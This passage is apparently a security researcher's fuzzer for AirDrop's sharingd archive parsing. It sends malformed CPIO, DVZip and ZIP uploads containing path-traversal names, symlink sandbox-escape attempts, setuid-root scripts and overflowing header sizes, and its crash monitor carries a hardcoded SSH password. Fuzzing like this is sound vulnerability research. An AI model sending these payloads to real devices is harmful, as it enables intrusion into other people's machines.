#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║              AirDrop Archive Parser Fuzzer (CPIO / DVZip / ZIP)             ║
║                                                                            ║
║  Targets the deep parsing code in sharingd that handles /Upload payloads:  ║
║    • CPIO odc (070707) & newc (070701) header parsing                      ║
║    • DVZip chunked zlib decompression                                      ║
║    • gzip wrapper decompression                                            ║
║    • BOM (Bill of Materials) file extraction                               ║
║    • PKZip extraction (extractPKZip code path)                             ║
║    • Plist body on /Ask (PropertyListDecoder)                              ║
║    • Metadata consistency checks (FileSize vs actual, FileBomPath, etc.)   ║
║                                                                            ║
║  Flow: /Ask (valid plist) → 200 OK → /Upload (mutated archive)            ║
║  The /Ask must succeed first; then /Upload exercises archive parsing.      ║
║                                                                            ║
║  Usage:                                                                    ║
║    python3 fuzz_archive_parser.py -t <target_ipv6> [options]               ║
║    python3 fuzz_archive_parser.py -t fe80::2046:4bff:fe70:51e1 --duration 3600 ║
╚══════════════════════════════════════════════════════════════════════════════╝
"""

import argparse
import copy
import gzip
import hashlib
import io
import os
import plistlib
import random
import signal
import socket
import ssl
import struct
import sys
import threading
import time
import traceback
import uuid
import zlib
import zipfile
from datetime import datetime
from typing import Any, Dict, List, Optional, Tuple

# ─────────────────────────────────────────────────────────────────────────────
#  Constants
# ─────────────────────────────────────────────────────────────────────────────

SO_RECV_ANYIF = 0x1104
DEFAULT_PORT = 8770
DEFAULT_INTERFACE = "awdl0"
MAX_PAYLOAD_SIZE = 4 * 1024 * 1024  # 4MB cap per test case

ODC_MAGIC = b"070707"        # CPIO odc format (what AirDrop normally uses)
NEWC_MAGIC = b"070701"       # CPIO newc format (110-byte hex header, 4-byte alignment)
CRC_MAGIC  = b"070702"       # CPIO newc with CRC
BIN_LE_MAGIC = b"\xc7\x71"  # Binary CPIO little-endian
BIN_BE_MAGIC = b"\x71\xc7"  # Binary CPIO big-endian

# File modes
M_FILE    = 0o100644
M_DIR     = 0o040755
M_SLINK   = 0o120777
M_SUID    = 0o104755
M_SGID    = 0o102755
M_WWRITE  = 0o100666
M_EXEC    = 0o100755
M_BDEV    = 0o060660
M_CDEV    = 0o020666
M_FIFO    = 0o010644
M_SOCK    = 0o140755

# ─────────────────────────────────────────────────────────────────────────────
#  AWDL TLS Connection
# ─────────────────────────────────────────────────────────────────────────────

class TLSConn:
    """TLS connection over AWDL to sharingd port 8770."""

    def __init__(self, host: str, port: int = DEFAULT_PORT,
                 interface: str = DEFAULT_INTERFACE, timeout: float = 15):
        self.host = host
        self.port = port
        self.sock: Optional[ssl.SSLSocket] = None

        addr = f"{host}%{interface}" if "%" not in host and ":" in host else host
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.minimum_version = ssl.TLSVersion.TLSv1_2

        for res in socket.getaddrinfo(addr, port, socket.AF_INET6, socket.SOCK_STREAM):
            af, stype, proto, _, sa = res
            raw = socket.socket(af, stype, proto)
            raw.settimeout(timeout)
            try:
                raw.setsockopt(socket.SOL_SOCKET, SO_RECV_ANYIF, 1)
            except OSError:
                pass
            raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            raw.connect(sa)
            self.sock = ctx.wrap_socket(raw, server_hostname=None)
            return
        raise OSError(f"Cannot connect to [{host}]:{port}")

    def post(self, path: str, body: bytes,
             content_type: str = "application/octet-stream",
             extra_headers: dict = None,
             chunked: bool = False,
             timeout: float = None) -> Tuple[int, dict, bytes]:
        if timeout:
            self.sock.settimeout(timeout)

        req = bytearray()
        req += f"POST {path} HTTP/1.1\r\n".encode()
        req += b"User-Agent: AirDrop/1.0\r\n"
        if extra_headers:
            for k, v in extra_headers.items():
                req += f"{k}: {v}\r\n".encode()
        if content_type:
            req += f"Content-Type: {content_type}\r\n".encode()
        req += b"Connection: keep-alive\r\n"
        if chunked:
            req += b"Transfer-Encoding: chunked\r\n"
        else:
            req += f"Content-Length: {len(body)}\r\n".encode()
        req += b"\r\n"

        if chunked:
            self.sock.sendall(bytes(req))
            self.sock.sendall(f"{len(body):x}\r\n".encode() + body + b"\r\n")
            self.sock.sendall(b"0\r\n\r\n")
        else:
            self.sock.sendall(bytes(req) + body)

        return self._read_response()

    def _read_response(self) -> Tuple[int, dict, bytes]:
        buf = b""
        while b"\r\n\r\n" not in buf:
            chunk = self.sock.recv(4096)
            if not chunk:
                raise ConnectionError("Connection closed reading headers")
            buf += chunk
        hdr_end = buf.index(b"\r\n\r\n") + 4
        lines = buf[:hdr_end].decode("iso-8859-1").split("\r\n")
        parts = lines[0].split(" ", 2) if lines else []
        if len(parts) < 2:
            raise ConnectionError(f"Invalid HTTP response: {lines[0][:80]!r}")
        try:
            status = int(parts[1])
        except ValueError:
            raise ConnectionError(f"Invalid HTTP status: {parts[1]!r}")
        headers = {}
        for line in lines[1:]:
            if ":" in line:
                k, v = line.split(":", 1)
                headers[k.strip().lower()] = v.strip()
        body = buf[hdr_end:]
        te = headers.get("transfer-encoding", "").lower()
        cl = headers.get("content-length")
        if "chunked" in te:
            # Read chunked transfer encoding
            body = self._read_chunked(body)
        elif cl:
            need = int(cl) - len(body)
            while need > 0:
                c = self.sock.recv(min(need, 65536))
                if not c:
                    break
                body += c
                need -= len(c)
        return status, headers, body

    def _read_chunked(self, initial: bytes) -> bytes:
        """Read chunked transfer encoding body."""
        buf = initial
        result = bytearray()
        while True:
            # Find chunk size line
            while b"\r\n" not in buf:
                c = self.sock.recv(4096)
                if not c:
                    return bytes(result)
                buf += c
            line_end = buf.index(b"\r\n")
            size_str = buf[:line_end].decode("iso-8859-1").strip()
            if not size_str:
                # Skip empty lines
                buf = buf[line_end + 2:]
                continue
            try:
                chunk_size = int(size_str, 16)
            except ValueError:
                # Not a valid chunk size, return what we have
                return bytes(result)
            if chunk_size == 0:
                # Final chunk; consume trailing \r\n
                buf = buf[line_end + 2:]
                # Read trailing headers/CRLF if any
                while b"\r\n" not in buf:
                    c = self.sock.recv(4096)
                    if not c:
                        break
                    buf += c
                return bytes(result)
            buf = buf[line_end + 2:]
            # Read chunk_size bytes
            while len(buf) < chunk_size + 2:  # +2 for trailing \r\n
                c = self.sock.recv(min(chunk_size + 2 - len(buf), 65536))
                if not c:
                    result += buf[:chunk_size]
                    return bytes(result)
                buf += c
            result += buf[:chunk_size]
            buf = buf[chunk_size + 2:]  # skip trailing \r\n

    def close(self):
        if self.sock:
            try:
                self.sock.close()
            except Exception:
                pass
            self.sock = None

    def __enter__(self): return self
    def __exit__(self, *a): self.close()


# ─────────────────────────────────────────────────────────────────────────────
#  CPIO Archive Builders
# ─────────────────────────────────────────────────────────────────────────────

def odc_entry(name: bytes, data: bytes, mode: int, ino: int,
              uid: int = 501, gid: int = 20, nlink: int = 1,
              mtime: int = 0, dev: int = 0, rdev: int = 0,
              namesize_override: int = None,
              filesize_override: int = None) -> bytes:
    """Build one odc CPIO entry (76-byte octal header)."""
    ns = namesize_override if namesize_override is not None else len(name)
    fs = filesize_override if filesize_override is not None else len(data)
    hdr = (
        ODC_MAGIC
        + b"%06o" % (dev & 0o777777)
        + b"%06o" % (ino & 0o777777)
        + b"%06o" % (mode & 0o777777)
        + b"%06o" % (uid & 0o777777)
        + b"%06o" % (gid & 0o777777)
        + b"%06o" % (nlink & 0o777777)
        + b"%06o" % (rdev & 0o777777)
        + b"%011o" % (mtime & 0o77777777777)
        + b"%06o" % (ns & 0o777777)
        + b"%011o" % (fs & 0o77777777777)
    )
    return hdr + name + data


def newc_entry(name: bytes, data: bytes, mode: int, ino: int,
               uid: int = 501, gid: int = 20, nlink: int = 1,
               mtime: int = 0, devmajor: int = 0, devminor: int = 0,
               rdevmajor: int = 0, rdevminor: int = 0,
               check: int = 0, magic: bytes = NEWC_MAGIC,
               namesize_override: int = None,
               filesize_override: int = None) -> bytes:
    """Build one newc CPIO entry (110-byte hex header, 4-byte aligned)."""
    ns = namesize_override if namesize_override is not None else len(name)
    fs = filesize_override if filesize_override is not None else len(data)
    hdr = (
        magic
        + b"%08X" % (ino & 0xFFFFFFFF)
        + b"%08X" % (mode & 0xFFFFFFFF)
        + b"%08X" % (uid & 0xFFFFFFFF)
        + b"%08X" % (gid & 0xFFFFFFFF)
        + b"%08X" % (nlink & 0xFFFFFFFF)
        + b"%08X" % (mtime & 0xFFFFFFFF)
        + b"%08X" % (fs & 0xFFFFFFFF)
        + b"%08X" % (devmajor & 0xFFFFFFFF)
        + b"%08X" % (devminor & 0xFFFFFFFF)
        + b"%08X" % (rdevmajor & 0xFFFFFFFF)
        + b"%08X" % (rdevminor & 0xFFFFFFFF)
        + b"%08X" % (ns & 0xFFFFFFFF)
        + b"%08X" % (check & 0xFFFFFFFF)
    )
    # Pad name to 4-byte boundary (header + name must be multiple of 4)
    hdr_plus_name = hdr + name
    name_pad = (4 - (len(hdr_plus_name) % 4)) % 4
    # Pad data to 4-byte boundary
    data_pad = (4 - (len(data) % 4)) % 4 if data else 0
    return hdr_plus_name + b"\x00" * name_pad + data + b"\x00" * data_pad


def odc_trailer() -> bytes:
    return odc_entry(b"TRAILER!!!\x00", b"", mode=0, ino=0,
                     uid=0, gid=0, nlink=0, mtime=0)


def newc_trailer(magic: bytes = NEWC_MAGIC) -> bytes:
    return newc_entry(b"TRAILER!!!\x00", b"", mode=0, ino=0,
                      uid=0, gid=0, nlink=0, mtime=0, magic=magic)


def build_simple_cpio(filename: str, filedata: bytes,
                      fmt: str = "odc") -> bytes:
    """Build a minimal valid CPIO archive."""
    now = int(time.time())
    fn = f"./{filename}".encode("utf-8") + b"\x00"
    if fmt == "odc":
        ar = bytearray()
        ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
        ar += odc_entry(fn, filedata, mode=M_FILE, ino=2, mtime=now)
        ar += odc_trailer()
    else:
        ar = bytearray()
        ar += newc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
        ar += newc_entry(fn, filedata, mode=M_FILE, ino=2, mtime=now)
        ar += newc_trailer()
    return bytes(ar)


# ─────────────────────────────────────────────────────────────────────────────
#  DVZip / Compression Helpers
# ─────────────────────────────────────────────────────────────────────────────

def dvzip_compress(data: bytes, chunk_size: int = 0x10000) -> bytes:
    """Standard DVZip: [4-byte BE length][zlib chunk]..."""
    out = bytearray()
    off = 0
    while off < len(data):
        c = zlib.compress(data[off:off + chunk_size], 6)
        out += struct.pack(">I", len(c)) + c
        off += chunk_size
    return bytes(out)


def gzip_compress(data: bytes) -> bytes:
    """Gzip-wrap data (alternative compression path)."""
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode="wb") as g:
        g.write(data)
    return buf.getvalue()


def build_pkzip(filename: str, filedata: bytes) -> bytes:
    """Build a PKZip (ZIP) archive — exercises extractPKZip code path."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(filename, filedata)
    return buf.getvalue()


# ─────────────────────────────────────────────────────────────────────────────
#  Plist Helpers (for /Ask)
# ─────────────────────────────────────────────────────────────────────────────

def make_ask_plist(filename: str = "test.txt", filesize: int = 12,
                   transfer_id: str = None, bom_path: str = None,
                   extra_fields: dict = None) -> Tuple[dict, str]:
    """Build a valid /Ask plist. Returns (plist_dict, transfer_id)."""
    tid = transfer_id or str(uuid.uuid4()).upper()
    plist = {
        "TransferID": {"id": tid},
        "TransferType": {"files": {}},
        "SenderComputerName": "FuzzMac",
        "BundleID": "com.apple.finder",
        "SenderModelName": "MacBookPro18,3",
        "SenderID": hashlib.md5(tid.encode()).hexdigest()[:12],
        "ConvertMediaFormats": False,
        "Files": [{
            "FileName": filename,
            "FileType": "public.data",
            "FileSize": filesize,
            "FileBomPath": bom_path or f"./{filename}",
            "FileIsDirectory": False,
            "ShouldConvertMediaFormats": False,
        }],
        "Items": [],
    }
    if extra_fields:
        plist.update(extra_fields)
    return plist, tid


def plist_encode(d: dict) -> bytes:
    return plistlib.dumps(d, fmt=plistlib.FMT_BINARY)


# ─────────────────────────────────────────────────────────────────────────────
#  Crash Monitor (SSH-based PID check)
# ─────────────────────────────────────────────────────────────────────────────

class CrashMonitor:
    """Monitor sharingd PID on target via SSH to detect crashes."""

    def __init__(self, ssh_host: str, ssh_user: str = "arash",
                 ssh_pass: str = "2551367"):
        self.ssh_host = ssh_host
        self.ssh_user = ssh_user
        self.ssh_pass = ssh_pass
        self.last_pid: Optional[int] = None
        self.crash_count = 0
        self.lock = threading.Lock()

    def get_pid(self) -> Optional[int]:
        """Get current sharingd PID."""
        import subprocess
        try:
            r = subprocess.run(
                ["ssh", "-o", "StrictHostKeyChecking=no",
                 "-o", "ConnectTimeout=5", "-o", "BatchMode=yes",
                 f"{self.ssh_user}@{self.ssh_host}",
                 "pgrep -x sharingd"],
                capture_output=True, text=True, timeout=10
            )
            if r.returncode == 0 and r.stdout.strip():
                return int(r.stdout.strip().split()[0])
        except Exception:
            pass
        return None

    def check(self) -> bool:
        """Check if sharingd crashed (PID changed). Returns True on crash."""
        pid = self.get_pid()
        if pid is None:
            return False
        with self.lock:
            if self.last_pid is None:
                self.last_pid = pid
                return False
            if pid != self.last_pid:
                self.crash_count += 1
                old = self.last_pid
                self.last_pid = pid
                return True  # PID changed = crash
            return False

    def collect_crashes(self) -> List[str]:
        """Collect crash reports from target."""
        import subprocess
        try:
            r = subprocess.run(
                ["ssh", "-o", "StrictHostKeyChecking=no",
                 "-o", "BatchMode=yes",
                 f"{self.ssh_user}@{self.ssh_host}",
                 "ls -1t ~/Library/Logs/DiagnosticReports/sharingd-*.ips 2>/dev/null | head -5"],
                capture_output=True, text=True, timeout=15
            )
            if r.returncode == 0:
                return [l.strip() for l in r.stdout.strip().split("\n") if l.strip()]
        except Exception:
            pass
        return []


# ─────────────────────────────────────────────────────────────────────────────
#  MUTATION STRATEGIES — The Core Fuzzing Logic
# ─────────────────────────────────────────────────────────────────────────────

# ─── Group 1: CPIO Structure Attacks ─────────────────────────────────────────

def mut_cpio_newc_format() -> Tuple[str, bytes]:
    """Send newc (070701) format instead of expected odc (070707).
    Tests if parser handles format confusion."""
    cpio = build_simple_cpio("test.txt", b"hello world\n", fmt="newc")
    return "cpio_newc_format", dvzip_compress(cpio)


def mut_cpio_crc_format() -> Tuple[str, bytes]:
    """Send CRC newc (070702) format."""
    now = int(time.time())
    ar = bytearray()
    ar += newc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now,
                     magic=CRC_MAGIC)
    ar += newc_entry(b"./test.txt\x00", b"hello\n", mode=M_FILE, ino=2,
                     mtime=now, magic=CRC_MAGIC, check=0xDEADBEEF)
    ar += newc_trailer(magic=CRC_MAGIC)
    return "cpio_crc_format", dvzip_compress(bytes(ar))


def mut_cpio_binary_le() -> Tuple[str, bytes]:
    """Send binary CPIO (little-endian) — oldest format."""
    # Binary format: 2-byte magic + 24 bytes of binary fields
    hdr = struct.pack("<HHHHHHHiHH",
        0x71C7,   # magic
        0,        # dev
        1,        # ino
        M_DIR,    # mode
        501,      # uid
        20,       # gid
        3,        # nlink
        0,        # mtime (32-bit)
        2,        # namesize (".\0")
        0         # filesize_hi (split into 2 shorts)
    )
    hdr += struct.pack("<H", 0)  # filesize_lo
    entry1 = hdr + b".\x00"
    # File entry
    content = b"fuzz data\n"
    name = b"./test.txt\x00"
    hdr2 = struct.pack("<HHHHHHHiHH",
        0x71C7, 0, 2, M_FILE, 501, 20, 1, 0,
        len(name), 0)
    hdr2 += struct.pack("<H", len(content))
    entry2 = hdr2 + name + content
    # Trailer
    tname = b"TRAILER!!!\x00"
    hdrt = struct.pack("<HHHHHHHiHH", 0x71C7, 0, 0, 0, 0, 0, 0, 0, len(tname), 0)
    hdrt += struct.pack("<H", 0)
    trailer = hdrt + tname
    return "cpio_binary_le", dvzip_compress(entry1 + entry2 + trailer)


def mut_cpio_mixed_formats() -> Tuple[str, bytes]:
    """Mix odc and newc entries in same archive — parser confusion."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += newc_entry(b"./test.txt\x00", b"mixed format!\n", mode=M_FILE,
                     ino=2, mtime=now)
    ar += odc_trailer()
    return "cpio_mixed_odc_newc", dvzip_compress(bytes(ar))


def mut_cpio_namesize_overflow() -> Tuple[str, bytes]:
    """namesize field larger than actual name — heap overread in BOMFSObjectNewFromPath."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    fn = b"./test.txt\x00"
    # Declare namesize = 0x10000 but only provide 12 bytes of name
    ar += odc_entry(fn, b"data\n", mode=M_FILE, ino=2, mtime=now,
                    namesize_override=0x10000)
    ar += odc_trailer()
    return "cpio_namesize_overflow", dvzip_compress(bytes(ar))


def mut_cpio_namesize_zero() -> Tuple[str, bytes]:
    """namesize = 0 — test zero-length name handling."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./test.txt\x00", b"data\n", mode=M_FILE, ino=2,
                    mtime=now, namesize_override=0)
    ar += odc_trailer()
    return "cpio_namesize_zero", dvzip_compress(bytes(ar))


def mut_cpio_namesize_one() -> Tuple[str, bytes]:
    """namesize = 1 but name is longer — off-by-one boundary."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./very_long_filename_here.txt\x00", b"data\n",
                    mode=M_FILE, ino=2, mtime=now, namesize_override=1)
    ar += odc_trailer()
    return "cpio_namesize_one", dvzip_compress(bytes(ar))


def mut_cpio_filesize_huge() -> Tuple[str, bytes]:
    """Declare huge filesize but provide tiny data — integer overflow / OOB read."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./test.txt\x00", b"tiny", mode=M_FILE, ino=2,
                    mtime=now, filesize_override=0o77777777777)  # max octal
    ar += odc_trailer()
    return "cpio_filesize_huge", dvzip_compress(bytes(ar))


def mut_cpio_filesize_negative() -> Tuple[str, bytes]:
    """Declare filesize that wraps negative when interpreted as signed."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    # For newc format: 0xFFFFFFFF as filesize (signed = -1)
    ar += newc_entry(b"./test.txt\x00", b"data", mode=M_FILE, ino=2,
                     mtime=now, filesize_override=0xFFFFFFFF)
    ar += newc_trailer()
    return "cpio_filesize_negative", dvzip_compress(bytes(ar))


def mut_cpio_filesize_zero_with_data() -> Tuple[str, bytes]:
    """Filesize says 0 but entry has actual data — size/data desync."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./test.txt\x00", b"SURPRISE DATA AFTER ZERO SIZE\n",
                    mode=M_FILE, ino=2, mtime=now, filesize_override=0)
    ar += odc_trailer()
    return "cpio_filesize_zero_with_data", dvzip_compress(bytes(ar))


def mut_cpio_path_traversal_variants() -> Tuple[str, bytes]:
    """Multiple path traversal variants in one archive."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    traversals = [
        b"../../../tmp/pwned\x00",
        b"./../../../../../../etc/passwd\x00",
        b"./../../../Library/Preferences/com.apple.sharingd.plist\x00",
        b"..%2F..%2F..%2Ftmp%2Fpwned\x00",          # URL-encoded
        b"./..\\..\\..\\tmp\\pwned\x00",              # backslash
        b"./\x00/../../../tmp/pwned\x00",             # null in middle
        b".//tmp/pwned\x00",                          # double slash
        b"./.../.../tmp/pwned\x00",                   # triple dot
    ]
    path = random.choice(traversals)
    ar += odc_entry(path, b"TRAVERSAL_PROOF\n", mode=M_FILE, ino=2, mtime=now)
    ar += odc_trailer()
    return "cpio_path_traversal", dvzip_compress(bytes(ar))


def mut_cpio_symlink_chain() -> Tuple[str, bytes]:
    """Chain of symlinks: a→b→c→/etc/passwd — test symlink cycle detection."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./link_a\x00", b"./link_b", mode=M_SLINK, ino=2, mtime=now)
    ar += odc_entry(b"./link_b\x00", b"./link_c", mode=M_SLINK, ino=3, mtime=now)
    ar += odc_entry(b"./link_c\x00", b"/etc/passwd", mode=M_SLINK, ino=4, mtime=now)
    ar += odc_trailer()
    return "cpio_symlink_chain", dvzip_compress(bytes(ar))


def mut_cpio_symlink_circular() -> Tuple[str, bytes]:
    """Circular symlink: a→b→a — test infinite loop protection."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./loop_a\x00", b"./loop_b", mode=M_SLINK, ino=2, mtime=now)
    ar += odc_entry(b"./loop_b\x00", b"./loop_a", mode=M_SLINK, ino=3, mtime=now)
    ar += odc_trailer()
    return "cpio_symlink_circular", dvzip_compress(bytes(ar))


def mut_cpio_symlink_follow_write() -> Tuple[str, bytes]:
    """Create symlink to /tmp, then write file through it — sandbox escape."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./escape\x00", b"/tmp", mode=M_SLINK, ino=2, mtime=now)
    ar += odc_entry(b"./escape/pwned_via_symlink\x00",
                    b"SYMLINK_ESCAPE_PROOF\n", mode=M_FILE, ino=3, mtime=now)
    ar += odc_trailer()
    return "cpio_symlink_follow_write", dvzip_compress(bytes(ar))


def mut_cpio_hardlink_same_ino() -> Tuple[str, bytes]:
    """Two files with same inode — BOM hardlink handling."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./original.txt\x00", b"file content\n",
                    mode=M_FILE, ino=42, nlink=2, mtime=now)
    ar += odc_entry(b"./hardlink.txt\x00", b"",
                    mode=M_FILE, ino=42, nlink=2, mtime=now)
    ar += odc_entry(b"../../../tmp/escape_link\x00", b"",
                    mode=M_FILE, ino=42, nlink=3, mtime=now)
    ar += odc_trailer()
    return "cpio_hardlink_escape", dvzip_compress(bytes(ar))


def mut_cpio_device_files() -> Tuple[str, bytes]:
    """Create device file entries — may confuse extraction."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./null\x00", b"", mode=M_CDEV, ino=2, mtime=now,
                    rdev=0o000003)  # /dev/null = major 0, minor 3
    ar += odc_entry(b"./random\x00", b"", mode=M_CDEV, ino=3, mtime=now,
                    rdev=0o000016)
    ar += odc_entry(b"./sda\x00", b"", mode=M_BDEV, ino=4, mtime=now,
                    rdev=0o001000)
    ar += odc_entry(b"./fifo\x00", b"", mode=M_FIFO, ino=5, mtime=now)
    ar += odc_entry(b"./socket\x00", b"", mode=M_SOCK, ino=6, mtime=now)
    ar += odc_trailer()
    return "cpio_device_files", dvzip_compress(bytes(ar))


def mut_cpio_setuid_files() -> Tuple[str, bytes]:
    """SUID/SGID files — exercise security validation path."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./suid_root\x00", b"#!/bin/sh\nid\n",
                    mode=M_SUID, ino=2, mtime=now, uid=0, gid=0)
    ar += odc_entry(b"./sgid_wheel\x00", b"#!/bin/sh\nid\n",
                    mode=M_SGID, ino=3, mtime=now, uid=0, gid=0)
    ar += odc_entry(b"./suid_sgid\x00", b"#!/bin/sh\nid\n",
                    mode=0o106755, ino=4, mtime=now, uid=0, gid=0)
    ar += odc_trailer()
    return "cpio_setuid_files", dvzip_compress(bytes(ar))


def mut_cpio_1000_files() -> Tuple[str, bytes]:
    """1000 files — resource exhaustion, alloc pressure."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    for i in range(1000):
        fn = f"./f{i:04d}.txt".encode() + b"\x00"
        ar += odc_entry(fn, f"data_{i}\n".encode(), mode=M_FILE,
                        ino=i + 2, mtime=now)
    ar += odc_trailer()
    return "cpio_1000_files", dvzip_compress(bytes(ar))


def mut_cpio_deep_dirs() -> Tuple[str, bytes]:
    """200-level deep directory nesting — stack overflow test."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    path = "."
    for i in range(200):
        path += f"/d{i}"
        fn = path.encode() + b"\x00"
        ar += odc_entry(fn, b"", mode=M_DIR, ino=i + 2, nlink=2, mtime=now)
    fn = (path + "/payload.txt").encode() + b"\x00"
    ar += odc_entry(fn, b"DEEP_NEST\n", mode=M_FILE, ino=203, mtime=now)
    ar += odc_trailer()
    return "cpio_deep_200_dirs", dvzip_compress(bytes(ar))


def mut_cpio_long_filename() -> Tuple[str, bytes]:
    """Filename exceeding PATH_MAX (4096+) — buffer overflow test."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    lengths = random.choice([1024, 4096, 8192, 65535])
    long_fn = ("./" + "A" * (lengths - 2)).encode() + b"\x00"
    ar += odc_entry(long_fn, b"LONG\n", mode=M_FILE, ino=2, mtime=now)
    ar += odc_trailer()
    return f"cpio_filename_{lengths}", dvzip_compress(bytes(ar))


def mut_cpio_null_in_filename() -> Tuple[str, bytes]:
    """Null bytes embedded in filename — C string truncation."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    names = [
        b"./test\x00hidden.txt\x00",
        b"./\x00\x00\x00\x00\x00\x00\x00\x00\x00",
        b"./safe.txt\x00../../../etc/passwd\x00",
        b".\x00./test.txt\x00",
    ]
    fn = random.choice(names)
    ar += odc_entry(fn, b"NULL_NAME_TEST\n", mode=M_FILE, ino=2, mtime=now)
    ar += odc_trailer()
    return "cpio_null_in_name", dvzip_compress(bytes(ar))


def mut_cpio_no_trailer() -> Tuple[str, bytes]:
    """Archive without TRAILER!!! — test EOF handling."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./test.txt\x00", b"no trailer\n", mode=M_FILE,
                    ino=2, mtime=now)
    # No trailer!
    return "cpio_no_trailer", dvzip_compress(bytes(ar))


def mut_cpio_double_trailer() -> Tuple[str, bytes]:
    """Hidden data between two TRAILER entries."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    ar += odc_entry(b"./visible.txt\x00", b"visible\n", mode=M_FILE,
                    ino=2, mtime=now)
    ar += odc_trailer()
    ar += odc_entry(b"./hidden_post_trailer.txt\x00", b"HIDDEN!\n",
                    mode=M_FILE, ino=3, mtime=now)
    ar += odc_trailer()
    return "cpio_hidden_after_trailer", dvzip_compress(bytes(ar))


def mut_cpio_corrupt_header_fields() -> Tuple[str, bytes]:
    """Corrupt specific header fields with boundary values."""
    now = int(time.time())
    ar = bytearray()
    ar += odc_entry(b".\x00", b"", mode=M_DIR, ino=1, nlink=3, mtime=now)
    # Pick a field to corrupt
    field = random.choice(["mode", "uid", "gid", "nlink", "dev", "rdev", "mtime"])
    kwargs = {"mode": M_FILE, "ino": 2, "mtime": now}
    if field == "mode":
        kwargs["mode"] = random.choice([0, 0o777777, 0o177777, 0o111111, 0o666666])
    elif field == "uid":
        kwargs["uid"] = random.choice([0, 0o777777, 65534, 99])
    elif field == "gid":
        kwargs["gid"] = random.choice([0, 0o777777, 65534, 99])
    elif field == "nlink":
        kwargs["nlink"] = random.choice([0, 0o777777, 65535])
    elif field == "dev":
        kwargs["dev"] = random.choice([0o777777, 0, 255])
    elif field == "rdev":
        kwargs["rdev"] = random.choice([0o777777, 0, 0o000314])
    elif field == "mtime":
        kwargs["mtime"] = random.choice([0, 0o77777777777, 1, 0xFFFFFFFF])
    ar += odc_entry(b"./test.txt\x00", b"corrupt header\n", **kwargs)
    ar += odc_trailer()
    return f"cpio_corrupt_{field}", dvzip_compress(bytes(ar))


def mut_cpio_non_octal_digits() -> Tuple[str, bytes]:
    """Put non-octal ASCII in odc header fields — parser confusion."""
    now = int(time.time())
    cpio = build_simple_cpio("test.txt", b"test\n")
    buf = bytearray(cpio)
    # Corrupt a header field with non-octal digits (8, 9, A-F)
    # The odc header is 76 bytes, magic is first 6 bytes, then fields
    # dev is at offset 6-12, ino at 12-18, mode at 18-24
    target_offset = random.choice([6, 12, 18, 24, 30, 36, 42])
    for i in range(6):
        buf[target_offset + i] = random.choice(
            [ord('8'), ord('9'), ord('A'), ord('F'), ord('Z'), 0, 255]
        )
    return "cpio_non_octal_header", dvzip_compress(bytes(buf))


def mut_cpio_truncated() -> Tuple[str, bytes]:
    """Truncate CPIO archive at various points — EOF handling."""
    cpio = build_simple_cpio("test.txt", b"hello world\n")
    cut_pct = random.choice([10, 25, 50, 75, 90, 95])
    cut = max(1, len(cpio) * cut_pct // 100)
    return f"cpio_truncated_{cut_pct}pct", dvzip_compress(cpio[:cut])


def mut_cpio_unicode_filename() -> Tuple[str, bytes]:
